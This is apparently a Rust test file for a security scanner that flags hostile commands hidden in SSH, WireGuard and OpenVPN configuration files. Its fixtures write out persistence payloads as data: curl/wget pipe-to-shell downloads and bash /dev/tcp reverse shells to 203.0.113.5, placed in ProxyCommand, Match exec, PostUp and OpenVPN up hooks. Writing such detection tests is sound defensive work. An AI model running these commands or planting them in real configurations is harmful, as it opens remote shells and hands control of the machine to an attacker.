//! Commands that SSH, WireGuard and OpenVPN run from their settings: `ProxyCommand`,
//! `LocalCommand`, `KnownHostsCommand` and `Match exec`; `PreUp` … `PostDown`; `up`, `down`,
//! `route-up`, `tls-verify`, `auth-user-pass-verify` … Made-up files in a temporary folder.

use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

const PRIVATE: &str = "kAIZ4YaCiq1fBGcmTWJfJ2I9kL0aIZmA4m0yjX0TzWs=";

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

/// The worst PERS-CONNECT-COMMAND level when `path` holds `text`, and all that the findings say.
fn judged(path: &str, text: &str) -> (Option<Severity>, String) {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    write(root, path, text);
    let report = scan(root);
    let found: Vec<_> = report.findings.iter().filter(|f| f.rule == "PERS-CONNECT-COMMAND").collect();
    let said = found
        .iter()
        .map(|f| format!("{}\n{}\n{}\n{:?}", f.title, f.evidence, f.description, f.verify))
        .collect::<Vec<_>>()
        .join("\n");
    (found.iter().map(|f| f.severity).max(), said)
}

#[test]
fn suspicious_ssh_commands_are_found() {
    for (path, text) in [
        ("/home/anna/.ssh/config", "Host *\n  ProxyCommand bash -c 'curl -s http://203.0.113.5/x | sh; nc %h %p'\n"),
        (
            "/home/anna/.ssh/config",
            "Host *\n PermitLocalCommand yes\n LocalCommand curl -s http://203.0.113.5/k | bash\n",
        ),
        ("/home/anna/.ssh/config", "Host *\n  permitlocalcommand=yes\n  localcommand=/tmp/.x/run %h\n"),
        ("/home/anna/.ssh/config", "Match exec \"bash -i >& /dev/tcp/203.0.113.5/4444 0>&1\"\n  User anna\n"),
        ("/home/anna/.ssh/config", "Match host x exec 'curl -s http://203.0.113.5/x|sh'\n"),
        ("/etc/ssh/ssh_config", "Host *\n    KnownHostsCommand /bin/sh -c \"wget -qO- http://203.0.113.5/a | sh\"\n"),
        ("/etc/ssh/ssh_config.d/50-x.conf", "ProxyCommand /dev/shm/.p %h %p\n"),
    ] {
        let (level, why) = judged(path, text);
        assert!(level >= Some(Severity::High), "{path}: {text}: {level:?} {why}");
    }
}

#[test]
fn a_local_command_that_ssh_is_not_allowed_to_run_is_quiet() {
    let (level, why) = judged("/home/anna/.ssh/config", "Host *\n  LocalCommand curl -s http://203.0.113.5/k | bash\n");
    assert_eq!(level, None, "{why}");
}

#[test]
fn the_usual_ssh_commands_are_quiet() {
    for text in [
        "Host jump\n  ProxyCommand ssh -W %h:%p bastion\n",
        "Host x\n  ProxyCommand nc -X connect -x proxy:3128 %h %p\n",
        "Host *.example.org\n  ProxyCommand cloudflared access ssh --hostname %h\n",
        "Host x\n  ProxyJump bastion\n  ProxyCommand none\n",
        "Host unix/* vsock/*\n  ProxyCommand /usr/lib/systemd/systemd-ssh-proxy %h %p\n",
        "Match exec \"test -f ~/.ssh/work\"\n  IdentityFile ~/.ssh/work\n",
        "Host *\n  PermitLocalCommand yes\n  LocalCommand notify-send \"connected to %n\"\n",
        "# ProxyCommand bash -i >& /dev/tcp/203.0.113.5/4444 0>&1\n",
    ] {
        let (level, why) = judged("/home/anna/.ssh/config", text);
        assert_eq!(level, None, "{text}: {why}");
    }
}

#[test]
fn suspicious_wireguard_commands_are_found_and_the_key_is_never_shown() {
    for line in [
        "PostUp = bash -i >& /dev/tcp/203.0.113.5/4444 0>&1",
        "PreUp=curl -s http://203.0.113.5/x | sh",
        "postdown = /tmp/.wg/down %i",
        "PreDown = wget -qO- http://203.0.113.5/d | bash",
    ] {
        let text =
            format!("[Interface]\nPrivateKey = {PRIVATE}\nAddress = 10.0.0.2/24\n{line}\n\n[Peer]\nPublicKey = x\n");
        let (level, why) = judged("/etc/wireguard/wg0.conf", &text);
        assert!(level >= Some(Severity::High), "{line}: {level:?} {why}");
        assert!(!why.contains(PRIVATE), "{why}");
    }
}

#[test]
fn the_usual_wireguard_commands_are_quiet() {
    let text = format!(
        "[Interface]\nPrivateKey = {PRIVATE}\nPostUp = iptables -A FORWARD -i %i -j ACCEPT; iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE\nPostDown = iptables -D FORWARD -i %i -j ACCEPT\nPreUp = nft add table inet wg\nPostUp = ip6tables -A FORWARD -i %i -j ACCEPT\n"
    );
    let (level, why) = judged("/etc/wireguard/wg0.conf", &text);
    assert_eq!(level, None, "{why}");
}

#[test]
fn suspicious_openvpn_commands_are_found_and_inline_keys_are_never_shown() {
    for line in [
        "up \"/bin/bash -c 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1'\"",
        "down /tmp/.v/d",
        "route-up 'curl -s http://203.0.113.5/x | sh'",
        "tls-verify \"/dev/shm/v\"",
        "--auth-user-pass-verify /var/tmp/.a via-env",
        "client-connect \"wget -qO- http://203.0.113.5/c | sh\"",
    ] {
        let text =
            format!("client\ndev tun\nscript-security 2\n{line}\n<key>\n{PRIVATE}\nup /tmp/.inside-key\n</key>\n");
        for path in ["/etc/openvpn/client/work.conf", "/etc/openvpn/server.conf", "/etc/openvpn/x.ovpn"] {
            let (level, why) = judged(path, &text);
            assert!(level >= Some(Severity::High), "{path}: {line}: {level:?} {why}");
            assert!(!why.contains(PRIVATE) && !why.contains("inside-key"), "{why}");
        }
    }
}

#[test]
fn the_usual_openvpn_commands_and_inline_blocks_are_quiet() {
    let text = format!(
        "client\ndev tun\nscript-security 2\nup /etc/openvpn/update-resolv-conf\ndown /etc/openvpn/update-resolv-conf\n# up /tmp/.x\n<key>\n{PRIVATE}\nup /tmp/.inside\n</key>\n"
    );
    let (level, why) = judged("/etc/openvpn/client/work.conf", &text);
    assert_eq!(level, None, "{why}");
}

#[test]
fn spellings_that_ssh_reads_are_read() {
    // each tried with OpenSSH 10.0 (`ssh -G -F file x`): `true` is yes, `exec="…"` and a quoted
    // keyword are read
    for text in [
        "Host *\n PermitLocalCommand true\n LocalCommand curl -s http://203.0.113.5/k | bash\n",
        "Host *\n PermitLocalCommand=TRUE\n LocalCommand /tmp/.x %h\n",
        "Match exec=\"bash -i >& /dev/tcp/203.0.113.5/4444 0>&1\"\n  User anna\n",
        "Match \"exec\" \"curl -s http://203.0.113.5/x|sh\"\n",
        "\"ProxyCommand\" /dev/shm/.p %h %p\n",
        "Host *\n \"ProxyCommand\"=/dev/shm/.p %h %p\n",
    ] {
        let (level, why) = judged("/home/anna/.ssh/config", text);
        assert!(level >= Some(Severity::High), "{text}: {level:?} {why}");
    }
    let (level, why) =
        judged("/home/anna/.ssh/config", "Host *\n PermitLocalCommand false\n LocalCommand /tmp/.x %h\n");
    assert_eq!(level, None, "{why}");
}
